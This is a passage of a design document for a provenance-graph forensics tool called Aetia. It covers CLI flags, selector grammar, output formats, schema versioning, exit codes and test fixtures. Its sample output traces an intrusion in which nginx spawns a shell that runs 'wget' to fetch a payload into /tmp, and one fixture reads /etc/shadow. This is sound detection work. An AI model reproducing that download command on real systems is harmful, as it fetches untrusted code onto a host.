**Every input is opened before any is read, and the error names the one that would
not open.** Pass one opens them in order, so a file that is not a container was met
only once everything before it had been read: on the 24-file E5 trace that cost 924
seconds, and the message named no file, so which of the 24 it was had to be found by
hand. Opening all of them costs the container header and the schema in it, measured at
40 ms for 24 inputs against a build of 38 minutes, and decodes no record. A file past a
`--limit` is opened too, where the read would never have reached it: the list is what
the build was given, and a file in it that cannot be read is a defect in the arguments
rather than in the part that was read. Record counts are untouched, since nothing is
read. The shell
expands globs, not `build`, and shells sort `…bin.10` before `…bin.2`, so a
CADETS build checks the order itself: each input's first event timestamp is
compared with the last of the previous input that had any event timestamps (the
previous *spanned* input). When an input begins before that one ends, a lenient
build prints `INPUTS OUT OF ORDER` in its summary, naming both files, and writes
the snapshot. Under `--strict` the build fails, when that is the first condition
tripped, with `strict: out_of_order = 1 while indexing the input` and writes no
snapshot; that error is raised before any summary is rendered, so it names no
files. It is fatal only under `--strict`, in line with the other
suspicious-but-not-certainly-wrong conditions. The check is conservative by
design and is a guard, not a proof of order (Appendix A §2).

The other two adapters do not read one logical trace. `--source sysmon` reads
several files in turn into one graph. It has no entity index: identity comes from
the record itself, so a process or file named in two files is one node. A
`source_offset` does not run on across files (§4), and no order check is made.
`--source auditd` reads one input only.

`-` in place of a file reads the log from stdin (§5). It is accepted under
`--source auditd` only, alone, and without `--follow`: CADETS and Sysmon need
the whole input before they can map it.

Under CADETS, `--limit N` on `build` bounds both passes to the first N source
records (counting malformed ones), for fast iteration over a large trace. With
several inputs N bounds the **whole trace**, not each file. Both passes read the
same prefix, so the entity set is bounded too: an event in that prefix whose
subject or object is defined later in the trace is counted as "never defined",
which a bounded run expects and which is not evidence of damage. It is recorded
in the `IngestReport`, so a bounded build can never be mistaken for a full one —
and, for a CADETS read, it is kept distinct there from `truncated`, which
records a decode error that ended the read rather than a bound the operator
asked for. (A followed auditd build with `--limit` sets both on every snapshot;
see the `truncated` paragraph above.)

`--schema FILE` on `build` supplies the Avro schema for a raw datum stream (no
container header). A container file carries its own schema, so the flag is
unneeded for one; a raw stream without it is rejected. With several inputs the
one schema applies to all of them, which are chunks of one topic.

`--source` selects the adapter and defaults to `cadets`. `--schema` describes a
raw Avro datum stream, so under `--source auditd` and `--source sysmon` it is
**refused with an error, not ignored**. `--limit` is accepted under CADETS and
auditd, and under auditd it caps framed lines, not events, whether the log is
read once, followed or streamed. Under sysmon it is refused rather than accepted
and not applied. Accepting a flag that cannot mean what it says is the same
class of dishonesty as reporting an unmeasured number as zero, and silently
giving it a different meaning per adapter is worse. The same holds for more than
one input: `--source auditd` reads one log and **refuses several**, saying so.
An empty input list is an error under every adapter. **`--source auditd` refuses an
input that has lines and no audit record in them,** strict or not, and one that runs for
`MAX_UNFRAMED` bytes down a pipe or under `--follow` without a line end. Such an input is not
an audit log, and an empty graph would take the place of a sound snapshot. An input
of no lines is a log with nothing in it yet, and gives an empty graph. **`--source sysmon`
refuses a file whose events are all of other programs, and inputs of which damage leaves
no event** (D.2). Under
`--strict` that adapter also refuses any line that is not a record, an event the graph
rejects and a record read under a fallback assumption. It reports no kind conflict, and
its truncated reads are not held against `--strict`. Under `--follow` the read is always truncated, by
the operator's own request rather than by damage, and that alone does not
violate `--strict`; nor does a `--limit` that cuts a file, or a stream that
stops short of `eof`.

**`build` deduplicates by default; `--no-dedupe` opts out.** The collapse §5
describes — edges identical in all four of `(src, dst, kind, ts)` become one
edge keeping every one of their `source_offset`s — is what a bare `aetia build`
does. `--no-dedupe` keeps every edge and reproduces the pre-collapse graph,
which is how §5's duplicate-volume baseline stays reproducible rather than
historical. The default is not a library default: it is clap's, and
`build()`'s `dedupe` parameter is unchanged (§5, Stage 3).

`--dedupe` is **kept and accepted**, and is now a no-op, because the collapse it
asked for happens anyway. Command lines, scripts and this document's own earlier
examples keep working; removing it would break working invocations to save one
line of help text. It is **hidden** from `--help` (`hide = true`) rather than
removed, because a flag that does nothing has no place in the help a person
reads to decide something. Passing `--dedupe` **and** `--no-dedupe` is a clap
usage error, exit code 1, writing no snapshot — not a silent precedence rule. A
person who types both has contradicted themselves and is told so rather than
quietly given one of the two.

`--quick` on `bench` runs a reduced iteration count and fixture-scale inputs
only; it is the form CI executes.

### Selector grammar

```
Selector:
    path:<filesystem-path>
    pid:<pid>
    addr:<ip>            addr:<ip>:<port>
    addr:[<ip6>]         addr:[<ip6>]:<port>
    uuid:<entity-id>
    node:<node-id>
```

A bare argument is interpreted as `path:`. Documentation refers to this as the
**selector grammar**, and reserves the bare word "path" for the `path` graph
query. `path:` the selector scheme and `path(a, b)` the temporal query are
unrelated concepts and must not be described with shared vocabulary.

**A Windows path is matched ignoring ASCII case,** as the identity of a Windows file is
made (D.3). A path is one if it starts with a letter, `:` and a backslash, or with a
backslash. The graph keeps the spelling read first, and a machine often logs two: in a
real log of three machines, 8 of the 467 spellings found nothing while their file was in
the graph, `C:\Windows\system32\cmd.exe` among them. Every match is returned, also when
one is exact, because two machines can spell one path differently and an answer about one
of them would look like an answer about both. All other paths are matched as they stand.

The path index is in byte order, so this compares every path in it. On the E3 graph of
511,350 nodes that takes about 3 ms, too little to store a second index for, and a
snapshot made before needs no rebuild. The rule is in `aetia-graph`, so queries and labels
cannot differ in it.

**`addr:` names a network endpoint**, which no other scheme can reach: a
`NetFlowObject` carries `localAddress`/`localPort` and
`remoteAddress`/`remotePort` and no path, so the text output above renders an
endpoint while nothing could select one. `addr:<ip>` matches a node whose
local **or** remote address is that IP, at any port. `addr:<ip>:<port>` matches
only when **an address and the port paired with it** both match: a local
address is tested against the local port and a remote address against the
remote port, never crosswise, because a local address combined with a remote
port names a pairing that does not exist. The IP is parsed before any lookup,
so `addr:` cannot quietly accept a word and report no match. An IPv6 address
needs brackets to carry a port, since the last group of a bare one cannot be
told from a port; `describe` therefore brackets every IPv6 address it renders,
with a port or without, and normalises a bare one.

This scheme reached `aetia-eval` first, when retrieval evaluation shipped, so a
label file could anchor on an address while the command line could not query
one — and the command line did not fail, it read `addr:` as a filesystem path
and reported no match, which is the silent-wrong-answer class this project
exists to refuse. The grammar now exists in both crates. It is **copied, not
shared**: `aetia-cli` depends on `aetia-eval`, so sharing would invert the
dependency direction §1 forbids, exactly as for `parse_uuid`. Copied code
drifts, so the two implementations are pinned by a test that resolves the same
cases — matches, cross-pairings and a miss — through both and asserts the same
node ids. `aetia-eval` builds an address index once per run because one run
resolves tens of selectors against one graph; the CLI scans, because a command
resolves one.

Per section 4, a `path:` selector may resolve to several nodes. The default is
to **explain all of them**, segmented per node with its UUID and first/last
activity, preceded by a line stating how many matched. `--node <NodeId>`
selects one, and **must belong to the selector's resolution set**; a `--node`
outside that set is rejected rather than silently overriding the selector.

`--host <name>` keeps the matches on one host, compared ignoring ASCII case, before
`--node` picks among them. On `path` it applies to both ends. When it leaves nothing
the query exits 2 and says where to look:

```
no host named "gamma" in this snapshot; it has: alpha, beta
no entity matches path:/tmp/x on host beta; it matches on: alpha
```

It chooses where a query starts and does not fence in the walk. An answer that
crossed to another host would show it.

### Output formats

`--format text|json|dot|graphml` is the canonical option on every query command, and on
`inspect` (`text|json`). There is no separate `--json` flag with different
semantics.

**`text`** — human tree with evidence on every edge:

```
why path:/tmp/vUgefal   (1 match: 4b1e…c07, at 2018-04-06T11:32:18.442Z)

NetworkEndpoint 81.49.200.166:80                       [root]
└─ Recv    11:29:57.201  rec#18_402_119
   Process 4721  nginx  /usr/local/sbin/nginx
   └─ Spawn 11:31:04.883  rec#18_419_006
      Process 4988  sh  /bin/sh -c …
      └─ Spawn 11:31:05.019  rec#18_419_112
         Process 4991  wget  wget http://81.49.200.166/vUgefal
         └─ Write ×3  11:32:18.401→11:32:18.442  rec#18_429_372 (+2)
            File /tmp/vUgefal                          [target]

complete: true   roots: 1   truncated: 0   severed: 0   nodes: 5   edges: 6 (4 shown after collapse)
verified: no (section checksums were NOT checked; pass --verify to check them)
```

Indentation stops at 40 levels, which is step 20 of a closure tree and step 40 of
a route. Past it each line carries its step number instead, `[21]`, and an edge
marked `[n]` leaves the nearest node above it marked `[n]`; the answer ends with a
note saying so. Without a stop the output grows with the square of the depth. The
tree is drawn on an explicit stack, because its depth is the length of a causal
chain and the telemetry decides that.

When the snapshot holds two or more hosts the header names the target's, as in
`(3 matches: 77ae…, on ta1-cadets-1, at …)`, and `path` names one for each end on its
`resolved:` line. A node on another host than the answer's, or on none that is known,
ends in ` on <host>` or ` on unknown host`. With fewer hosts none of this is printed,
since it would say the same on every line. DOT puts the host on a second line of each
label that has one.

A process that started several programs is named by the first and the last, as in
`limits -C daemon /usr/local/sbin/nginx, then /usr/local/sbin/nginx`, with
`, then 1 more` between them when there are three. Starts of one path in a row count
once. They are read from the graph's `Exec` edges, whether or not the answer
crossed them. An answer that looks back names none started after its time, and
`impact`, `descendants` and `path` name them all. Two starts at one instant are in
the order of their records. DOT labels read the same.

A file that had several names is given its first and its last, as in
`File /etc/passwd+ (also /etc/passwd)`, or `(also /d and 2 more)` when there are others.
An answer that looks back leaves out a name first seen after its time.

The `verified:` line is printed by every answer. Under `--verify` it reads
`verified: every section checksum matches`. DOT carries the same sentence as a
comment, JSON and GraphML a boolean.

Terminal classification is visible in output: `[root]`,
`[truncated frontier]`, `[severed frontier]`, `[target]`. Reporting a truncated
frontier as a root would misrepresent an incomplete answer as a complete one.

Roles are not exclusive, and the labels are joined with `+` when a node holds
more than one: a `why` on a node whose only ancestry was dropped makes the
target itself the severed frontier, and printing `[target]` alone would delete
the only marker explaining `complete: false`. A severed frontier also carries
its drop reason beside the label, in text and in DOT, so the operator reading
`Reading the drop breakdown` in Appendix A can tell an expected gap from
damage without re-running the query as JSON.

**`json`** — the integration API, with its own `schema_version` that is
independent of the internal Rust structures, so internals can change without
breaking consumers:

One document per invocation, whatever the selector matched, so a consumer never
branches on whether it got one result or many. Keys are emitted in sorted order,
which is how they are shown here:

```json
{
  "identity": "node ids are local to this document and renumber on every build; ...",
  "provenance": {
    "deduped": false,
    "drops_naming_nothing": null,
    "inputs": [ { "name": "...", "records": 0 } ],
    "limit_applied": null,
    "read": { "truncated": false },
    "verified": false
  },
  "results": [
    {
      "query":  { "kind": "why", "selector": "...", "host": null, "target": 0, "entity": "...", "at": "..." },
      "graph":  { "source": "...", "format_version": 16, "node_count": 0, "edge_count": 0 },
      "result": { "complete": true, "truncation_reason": null },
      "nodes":  [],
      "edges":  [],
      "roots":  [],
      "truncated_at": [],
      "severed_at": [],
      "severed": []
    }
  ],
  "schema_version": 9
}
```

**`edges[].source_offsets` is an array.** Each edge object carries `src`, `dst`,
`kind`, `ts` and `source_offsets`: every record ordinal behind the edge,
ascending. A deduplicating build — the default — emits the collapsed groups'
full lists and a `--no-dedupe` build emits one-element arrays,
so a consumer never branches on which build it
is reading, and the query document is where §4's evidence chain is consumed:
emitting one offset of forty would break the promise at the point it matters
most. Replacing the scalar `source_offset` is a breaking change to the contract,
which is why the query document's `schema_version` moved from 2 to 3 and the
other two documents did not move. It moved again, from 3 to 4, when
`provenance` gained `deduped`: a new key in a documented contract. The inspect
document moved 3 to 4 for the same key in the same release, independently and
for its own reasons, and the bench document did not move then — it moved later,
1 to 2, for a key of its own, described below.

**`provenance` says what the snapshot was built from**, so an answer published
out of this document can be read without the shell history that produced it —
which Appendix A §5 requires of a recorded result. It is stated once, beside
`identity`, because it describes the snapshot rather than any one answer, and a
selector may match several entities. `inputs` is empty when the snapshot
recorded no manifest, which is a different statement from the key being absent.

**`query.host` is the `--host` given**, or `null`, and `nodes[].host` is each node's
own, or `null` where the log does not say.

**`nodes[].programs` is every program a process started**, oldest first, each a
`path` and a `ts`. `path` is `null` where the log names no file. The list is empty
for a node that is no process, and never `null`. It is bounded by the time asked
about as the text is, and starts of one path in a row are each listed. `cmdline` and
`exe_path` hold the first program read and say nothing of the others.

**`nodes[].names` is every name of a file that had several**, in order of the time each was
first seen, each a `path` and a `ts`. `path` beside it is the first one read. The list is
empty for a file of one name and for a node that is no file, and never `null`. It is
bounded by the time asked about, as `programs` is.

**It is not the same fact as `results[].result.complete`.** That describes the
walk: whether this answer stopped somewhere it should not. `provenance` describes
the graph underneath it. An answer taken from a truncated build can legitimately
report `complete: true` when nothing it traversed was severed, and a reader who
conflates the two will trust a partial graph. `aetia inspect` reports the same
two facts about the snapshot alone.

Arrays are sorted; no timings are present. Output is byte-stable across runs
and diffable in tests.

`inspect` text ends with the manifest, on lines after `read:` and `fidelity:`
and before `verified:`. For a two-input snapshot that qualified nothing:

```
read: complete
fidelity: nothing dropped, assumed or weakly keyed (this build declared each of these; it did not decline to say)
inputs: 2
  1: split-a.bin (8 records)
  2: split-b.bin (1 records)
```

The `fidelity:` line is printed on every snapshot, zeros included; §3 below says
why and gives the non-zero form.

The count is not pluralised, so a one-record input reads `(1 records)`. A
snapshot with no manifest, which an auditd build is, prints no `inputs:` line.

`inspect --format json` is a **separate document with its own
`schema_version`**, currently **9**. It is seven top-level groups beside that
version — `fidelity`, `graph`, `hosts`, `inputs`, `read`, `report` and `severance` —
plus `nodes_without_host`, a count, and `verified`, a bare boolean. Keys are emitted
in sorted order, which is how they are shown here:

```json
{
  "fidelity":  { "assumed_records": 0, "values_dropped": 0,
                 "weakly_keyed_entities": 0 },
  "file_names": { "files": 0, "later_names": 0 },
  "graph":     { "edge_count": 0, "format_version": 16, "node_count": 0 },
  "hosts":     [ { "name": "", "nodes": 0 } ],
  "inputs":    [ { "name": "", "records": 0 } ],
  "nodes_without_host": 0,
  "read":      { "truncated": false },
  "report":    { "adapter_version": "",
                 "attr_conflict_samples": [ { "discarded": "", "field": "",
                                              "node": 0 } ],
                 "attr_conflicts": 0, "attr_conflicts_by_field": { "": 0 },
                 "deduped": false,
                 "duplicate_edges": 0,
                 "events_dropped": 0, "events_malformed": 0, "events_mapped": 0,
                 "events_seen": 0, "events_unsupported": 0, "kind_collisions": 0,
                 "limit_applied": null, "source_name": "",
                 "unattributable_drops": 0 },
  "schema_version": 10,
  "severance": { "drops_naming_nothing": null, "inbound": 0, "nodes": 0,
                 "outbound": 0 },
  "verified": false
}
```

**`verified` is a property of the read, not of the snapshot.** It says whether
`--verify` checked every section checksum on this invocation. `false` means
nothing was checked — never that a check failed, because a failed check exits
non-zero and prints no document at all. Before it existed, `--format json` and
`--verify --format json` rendered byte-identical documents, so a machine
consumer could not tell a checked read from an unchecked one in either
direction; the text output at least said so when the flag was on, though only by
the presence of a line, which made its absence the signal. Both now state it
either way, for the reason 13.4 gives about `complete`: an absent warning is not
a statement, and a reader who does not know a flag exists reads silence as
assurance.

`read` is a group of its own rather than a `truncated` key inside `report`,
because `truncated` already means a **budget cap** in the query document above.
Keeping the read's completeness in its own group stops one word carrying two
meanings on the machine-readable surface, as the `read:` noun does in text.
`inputs` is an array in the order the inputs were given, one object per input,
and is empty (`[]`) for a snapshot with no manifest. `deduped` sits inside
`report` rather than in a group of its own, beside `limit_applied` and the
`duplicate_edges` count it qualifies: `read` exists only because the word
`truncated` already means a budget cap in the query document, and `deduped`
carries no such collision. `schema_version` moved
from 1 to 2 when `read` was added, from 2 to 3 when `inputs` was added, and
from 3 to 4 when `report` gained `deduped`, and from 4 to 5 when `fidelity`
was added, carrying the three counters of what the build qualified,
and from 5 to 6 when `report` gained `attr_conflicts_by_field` and
`attr_conflict_samples`, which say which attributes disagreed and show where,
since this object is a documented contract and each was a new key, from 6
to 7 when `severance` gained `drops_naming_nothing`, from 7 to 8 when `verified` was
added, from 8 to 9 when `hosts` and `nodes_without_host` were, and from 9 to 10 when
`file_names` was.

`file_names` counts the files that had several names, and the names they had besides the
first. The text form is `file names: 57 besides the first, of 55 files`, left out when
there are none.

`hosts` lists every host with a node, by name, and is never cut short. The text form
is one line after `edges:`, `hosts: 2 (alpha: 3 nodes, beta: 2 nodes)`. It names ten
at most and says how many more there are, adds `no host: N nodes` when some have
none, and is left out when no host is known. Both read counts made at freeze, so
`inspect` still scans no node.

**`severance.drops_naming_nothing` is always `null`, and that is the point.**
The three figures beside it count only the drops that named what was severed, and
entities with a side the log never gives: a unix socket whose other side CADETS
does not name, and a process Sysmon gives an all-zero GUID.
How many named nothing is read from the builder before the freeze and is not
persisted (the entry in `limitations.md` weighs that against a format bump), so
no snapshot can answer it and this command will not invent a 0. `null` states
"not stored", which is a different fact from zero and the one true of every
snapshot; the text output says the same in a sentence under the two figures. A
consumer that reads `nodes` as a measure of what the input lost is reading the
adapter’s reticence as the input’s completeness, and on real data the gap is
wide: over 20,000 CADETS records, 9,423 of 9,549 unsupported events named
nothing, so 35 severed nodes spoke for 126 drops. The
other JSON documents version independently: the query document above, now at
`schema_version` 9 (2 when it gained its own `provenance` block, 3 when
`edges[].source_offset` became the array `edges[].source_offsets`, which is the
list of every record behind the edge, 4 when `provenance` gained `deduped`, 5
when `provenance` gained `drops_naming_nothing` and `nodes[]` gained `gid` —
two changes that each move this version, taken together so it moves once, 6
when `provenance` gained `verified`, 7 when `query` and `nodes[]` gained `host`,
8 when `nodes[]` gained `programs`, 9 when it gained `names`, every name of a file that
had several, each with the time it was first seen),
`aetia bench --out`, now at **3** (2 → 3 when the benchmark could measure
telemetry already on disk), and `aetia eval --out`, now at **4** (1 → 2
when a scenario gained the two coverage statuses and the aggregate the two
counts that go with them, §9; 2 → 3 when the evaluation document recorded the
bound every closure ran under; 3 → 4 when a label could name its host). Adding the manifest here touched none of them, adding
`deduped` to the snapshot moved the first two for their own reasons and left
bench alone, and
the four versions must never be moved together — they are separate contracts
that happen to describe the same snapshot.

**Four documents Aetia writes; one schema it reads.** Those four — query,
inspect, bench, eval — are outputs, and the rule above governs them. The label
file `aetia eval --labels` consumes is the other direction: an **input** schema,
at `schema_version` **3**, so a loader can refuse a shape it does not understand
instead of misreading it (§9). Input and output schemas are both versioned,
independently, and neither set moves with the other: a new key in the label file
does not touch the eval document, and a new key in the eval document does not
touch the label file. The eval document is also the newest contract on this
project and the one to watch, because its shape changed once — `malformed`
replaced `unresolved_attempted` — while the version stayed at 1. That was
correct only because nothing had shipped; from the merge of that work onward any
change to its shape bumps it like every other document here.

**Two of the five versions moved in one change, and that is coincidence rather
than coupling.** The coverage declaration (§9) moved the label schema 1 → 2,
because a scenario gained `coverage` and `coverage_note`, and the eval document
1 → 2, because a scenario gained two statuses and the aggregate two counts. Both
moved for a key of their own, each judged on its own shape, and neither moved
because the other did: a later change to the label file will not touch the eval
document. The snapshot `FORMAT_VERSION` was **not** involved — that change is
not a snapshot change — and neither were the query and bench documents. Reading
the pair as one version would reintroduce exactly the coupling the rule above
forbids. The same two moved together again for `host` (§9), the label schema 2 → 3
and the eval document 3 → 4, each for a key it had gained itself.

**The bench document's 1 → 2 is the first time it has ever versioned**, and it
moved for a key of its own: `config.deduped`, which records whether the build
the benchmark measured collapsed duplicate edges (§9). It did not move when the
snapshot gained `deduped` and the other two documents did, and they did not move
when it gained this key. That is the independence rule above being exercised
rather than merely stated. Its 2 → 3 is the same again: `config.workload`
became a tagged union so a real input's identity could not be read as a
generated trace's parameters (§9), and nothing else in the project moved for
it — not the snapshot, not the query or inspect documents, not the eval
document or the label-file input schema.

The eval document arriving at 1 while none of the other three moved is the same
rule exercised again, from the other end: a whole new contract is not a
revision of the existing ones.

**`dot`** — Graphviz, for visual inspection. No stability guarantee.

**`graphml`** — one GraphML document for loading into a graph tool, **with** a
stability guarantee: its own document version, typed keys, byte-stable output.
It is specified in §13, and it is the opposite claim to `dot`.

### Parallel-edge collapse is display-only

Forty thousand `Read` edges render as one edge with a count, first and last
timestamps, and a representative `source_offset`. The graph, the query result,
and every metric see all forty thousand. No display optimization may propagate
backward into query semantics.

**This is not the collapse `aetia build` performs at freeze time, and the two
must not be confused.** The forty thousand `Read`s differ *in time*, which the
build-time collapse never touches (§5), so they are still forty thousand edges
in a deduplicated snapshot and this paragraph stands as written — the default
changing did not change it. Display collapse groups by
`(src, dst, kind)` at render time and changes nothing stored; the build-time
collapse merges
edges identical in `(src, dst, kind, ts)` at freeze time and changes what is
stored.

**A displayed count is a count of records.** An edge's multiplicity is its
offset-list length, and the renderers sum list lengths rather than counting
edges, so `Write x3` reads the same whether the three records are three edges
(`--no-dedupe`) or one edge with three offsets (the default). Counting edges
there would have understated telemetry on a deduplicated build as `x1`. The
path renderer, which draws one edge per step, shows the same fact as a `(+N)`
suffix, N being the offset-list length less one, the idiom the tree already
used for a collapsed group. In both, `rec#` names the first record and the rest
are in `source_offsets`. On a snapshot whose offset index has rotted the list is
empty, and both renderers print `rec#?` rather than a number: a substituted
ordinal would point an operator at a record that did not produce the edge, which
is worse than naming the gap.

Checked by comparing one trace built both ways: the tree lines are
byte-identical, `dot` output is byte-identical whole, and path text is identical
once the `(+2)` a collapsed edge adds is accounted for.

**One figure does differ, deliberately.** The closure footer's `edges:` is the
number of edges **in the subgraph the query returned** — `sg.edges.len()` — which
is the same figure as the length of the JSON `edges` array. It is **not**
`counts().edges`, which is the edge count of the whole graph: in §5's E3
measurement the same query's closure holds 280,584 edges against the graph's
6,336,441, so the two are not one number by any route. The footer counts the
edges the traversal visited, nothing wider.

**The parenthetical that sometimes follows it obeys a rule, not a flag.**
`(N shown after collapse)` is appended exactly when the number of display rows
differs from the number of stored edges in the closure — that is, when some
`(src, dst, kind)` group in the answer holds more than one stored edge — and is
omitted when they agree. So a deduplicated build is *not* the build that prints
a bare `edges: N`: it still prints the parenthetical whenever a
`(src, dst, kind)` group spans several timestamps, which is the common case on
real telemetry, and omits it only where every group in the answer sits at a
single timestamp. The small trace the tests compare both ways is such a case,
which is why a plain build there prints `edges: 6 (4 shown after collapse)` and
the deduplicated build of the same trace prints `edges: 4`: an illustration of
the rule above, not a rule of its own.

The drop in edges visited is the point of the collapse, so the footer reports
it,
and the record-level truth lives in the per-edge `x{count}` multiplicity, the
`(+N)` suffix and `source_offsets`. The node set, roots, severed frontiers,
`complete`, and the multiset of edges by `(src, dst, kind, ts)` with
multiplicity are identical between the two builds, which is the sense in which
the collapse changes no answer — and the sense in which making it the default
changed no answer either.

### Timings

`--stats` writes timing to stderr. Machine-readable output never contains it.

### Exit codes (public contract)

| Code | Meaning |
|---|---|
| 0 | success (including an incomplete result, when `--fail-on-truncated` is absent) |
| 1 | operational or internal error |
| 2 | selector matched nothing |
| 3 | result incomplete — budget truncated or a severed frontier; emitted only with `--fail-on-truncated` |

This distinguishes "the query worked and found nothing", "the query worked but
was incomplete" (a budget truncated it, or a frontier was severed by records the
adapter could not use), and "the query failed".

A reader that closes the output early, as `head` does, changes none of these.
Output that could not be written for any other reason is a 1, since what was
written is cut short and does not say so.

**`eval` obeys the same contract, and its non-zero is 1.** It exits 1 when any
scenario's anchor did not resolve, when a scenario's coverage declaration was
contradicted by an anchor that resolved, when any label selector was malformed,
or when an evaluated scenario resolved no `present` label at all — one rule,
stated in `eval_cmd.rs` beside the code that applies it. Two things are **not**
in that rule: a well-formed selector that matched no node, which is a finding
about the trace; and a coverage declaration the dataset bore out, which is an
expected operational state. Both exit 0. The document is still written on a
non-zero exit, so partial results stay inspectable. The exception is a snapshot
that fails a checksum or holds an impossible value: that exits 1 and writes
nothing, because no part of such a result can be relied on.

**Why 1 and not 2.** Code 2 has a real claim on it — an unresolvable anchor
literally is a selector matching nothing — and it was rejected anyway, for two
reasons. The table's purpose is to separate "the query worked and found nothing"
from "the query failed", and an evaluation that could not run at all is the
latter: there is no valid empty answer to report, only bad input. And an anchor
failure covers both a malformed selector and a well-formed one that matched
nothing, while `query` already returns **1** for a malformed selector — so one
code cannot be 2 without making the same defect report two different statuses
depending on which command met it.

## 8. Test Strategy

Development is test-first: fixture and failing test before implementation.

### Fixtures

Fixtures are **code, not a directory of records**: `crates/aetia-fixtures`
builds each scenario on demand, either as a `Graph` through the builder or as a
hand-written CADETS trace written into a caller-supplied temporary directory.
The byte-exact expected CLI output lives beside the tests that compare it, in
`crates/aetia-cli/tests/golden/`. An earlier draft of this section described a
`fixtures/<scenario>/` tree holding `source.json`, `expected/*.json` and
`meta.toml`; no such tree exists or has existed. Each fixture pins one claim.

| Fixture | Pins |
|---|---|
| `wget-drop` | end-to-end motivating scenario; `why` returns exactly the five-node chain |
| `false-dependency` | process writes F at t1, reads `/etc/shadow` at t2 > t1; `why(F)` must not contain shadow |
| `recreated-path` | one filesystem path, two File UUIDs; both explained, segmented |
| `read-storm` | 40k `Read` edges; display collapse correct, `--max-edges` truncates with reason, metrics see all 40k |
| `cycle` | mutual influence P→F→P; traversal terminates without duplicate nodes |
| `malformed` | drop and malformed accounting exact; `--strict` fails, default does not |
| `multi-root` | two independent entry points; both classified as roots, neither dropped |
| `severed-frontier` | a severed frontier is reported as such and never as a root; `complete` is false; an interior drop leaves it true |
| `pipe-flow` | pipe-mediated flow reaches the writer through the pipe node, with both pipe edge directions and the time filter respected |

The `path_severed_*` fixtures pin the completeness rule of §6, one claim each.
They are `Graph`s built through the builder like the table above, and are
deliberately not in `aetia_fixtures::all()`: `all()` is the set written to disk
for the CLI's shared snapshot directory, and a test that needs one of these
writes it under its own name, because tests run concurrently.

| Fixture | Pins |
|---|---|
| `path-severed-shallow` | a route exists and a node expanded before the target was severed outbound; the route is real and its minimality is not |
| `path-severed-frontier` | no route exists and the node the search exhausted was severed outbound, so the absence is unproven — the counterpart of the proven absence |
| `path-severed-deeper` | the severance is deeper than the level that found the target, so it is NOT reported: this is the conservatism bound §6 says a test pins so it cannot widen silently |
| `path-severed-ordered` | two severed nodes entering the search's list in descending id order; `severed_at` comes back sorted ascending whatever order they were found in |
| `path-severed-off-route` | a severed node the search expanded but the route never visits; the answer is incomplete and dot must count it without drawing it |
| `path-severed-two-reasons` | two severed nodes with two SEPARATE drops, so each renderer must read the reason per node rather than broadcast the first one, and one of them severed both ways, so `direction` must be derived rather than constant |

`path-severed-two-reasons` exists because the other five cannot distinguish a
per-node reason from a broadcast one: four sever a single node, and
`path-severed-ordered` severs two through one `note_drop`, so both read the same
string. One mutation per renderer survived the whole suite until it was added.
Appendix A tells an operator to read that reason to tell an expected gap from
real damage, so the wrong node's reason sends an investigation at the wrong
telemetry record.

`false-dependency` is the decisive test. It fails under a time-blind traversal.
If it ever passes without the time filter, the time model — and the design's
central correctness claim — is broken.

`severed-frontier` is its counterpart for the second correctness claim: it
fails under a severance-blind traversal. If it ever passes with
`complete: true`, drop accounting has stopped reaching the answer. It severs on
a DAMAGE-class drop — a write into the pipe whose subject no record in the file
defines — because only a drop that lost a real edge can prove anything here: a
GAP-class drop loses none and is deliberately not attributed. Its `why` output
is pinned by golden in text, JSON and DOT, so the severed role, the drop reason
beside it and the severed count cannot quietly stop being rendered.

### auditd fixtures

The auditd adapter's traces are hand-written audit lines in `aetia-fixtures`
rather than directories of records, because a text log needs no writer. Every
path, pid, inode, uid and address in them is invented and the addresses are
TEST-NET-1 (192.0.2.0/24): nothing from a real capture reaches the repository.

| Fixture | Pins |
|---|---|
| `auditd_clean_trace` | seven groups producing all eight mapped edge kinds exactly once, in log order |
| `auditd_clean_enriched_trace` | the same trace in `ENRICHED` format, asserted **indistinguishable** from the RAW one: identical events, identical entity ids, identical counts |
| `auditd_false_dependency_trace` | the decisive property, carried to a second adapter and proven by a walk (§12.0) |
| `auditd_damaged_trace` | one case per drop class: a gap, an attributed damage, an unparseable line, an unattributed damage |
| `auditd_pid_reuse_trace` | a reused pid becomes two `(pid, generation)` entities, never one collapsed node |
| `auditd_open_directories_trace` | names given relative to an open directory or the working directory, and the two cases where the log no longer says which |

The equivalence assertion is the one that matters most. §12.5 records why: a test
that only parses the enriched format would have passed throughout the period
when the adapter could not read it.

### Edge deduplication

The collapse (§5) makes one claim — that collapsing edges identical in
`(src, dst, kind, ts)` changes no answer — and the claim is only worth what the
tests behind it are. They are recorded here because the work's own design
document was folded into this one and deleted when it shipped, so this table is
the only place in the repository that says what was promised and where it is
proved. Every row below was checked against the named test. The last block of
rows arrived with the second half of the work, when the collapse became the
default, and was folded in the same way.

| Claim | Where |
|---|---|
| over all seven scenario fixtures: node count, the edge multiset weighted by offset count, every offset, `duplicate_edges` and `severed_nodes` all unmoved | `dedupe_preserves_every_scenario_fixture`, `crates/aetia-cli/tests/dedupe_equivalence.rs` |
| a doubled CADETS trace collapses exactly two-to-one, and `why` answers identically | `dedupe_changes_no_answer_when_it_actually_collapses`, same file |
| a mixed graph whose offset-list sizes are `[1, 1, 1, 3]` answers identically across five query shapes | `dedupe_collapses_a_mixed_graph_without_moving_an_answer`, same file |
| the false-dependency guarantee through the auditd adapter, at one copy of the trace and at two | `dedupe_keeps_the_false_dependency_guarantee_through_auditd`, same file |
| every source offset preserved, compared as sorted multisets, in the graph and again in the JSON document | the `offsets` and `edge_rows` helpers, asserted by three of the four tests above (the doubled trace, the mixed graph and auditd); `dedupe_preserves_every_scenario_fixture` checks the graph's offsets but never builds a JSON document, and `dedupe_with_a_limit_records_the_limit_and_answers_like_a_plain_prefix` below asserts both as well |
| `duplicate_edges` is unchanged by the collapse, so §5's baseline survives | `dedupe_preserves_every_scenario_fixture`; and `dedupe_does_not_change_the_duplicate_edge_metric`, `crates/aetia-graph/tests/snapshot_roundtrip.rs` |
| the same `(src, dst, kind)` at two timestamps stays two edges | `edges_differing_only_in_time_are_not_collapsed`, `snapshot_roundtrip.rs` |
| `collapse` counts records rather than edges | `collapse_counts_records_not_edges_under_dedupe`, the test module of `crates/aetia-cli/src/render/mod.rs` |
| a path answer names every record behind a collapsed edge, and a plain path carries no `(+N)` at all | inside `dedupe_collapses_a_mixed_graph_without_moving_an_answer` |
| `dot` output byte-identical between the two builds | same test |
| 34 identical edges become one edge carrying 34 offsets, and survive the loader | `identical_edges_collapse_into_one_carrying_every_offset`, `snapshot_roundtrip.rs` |
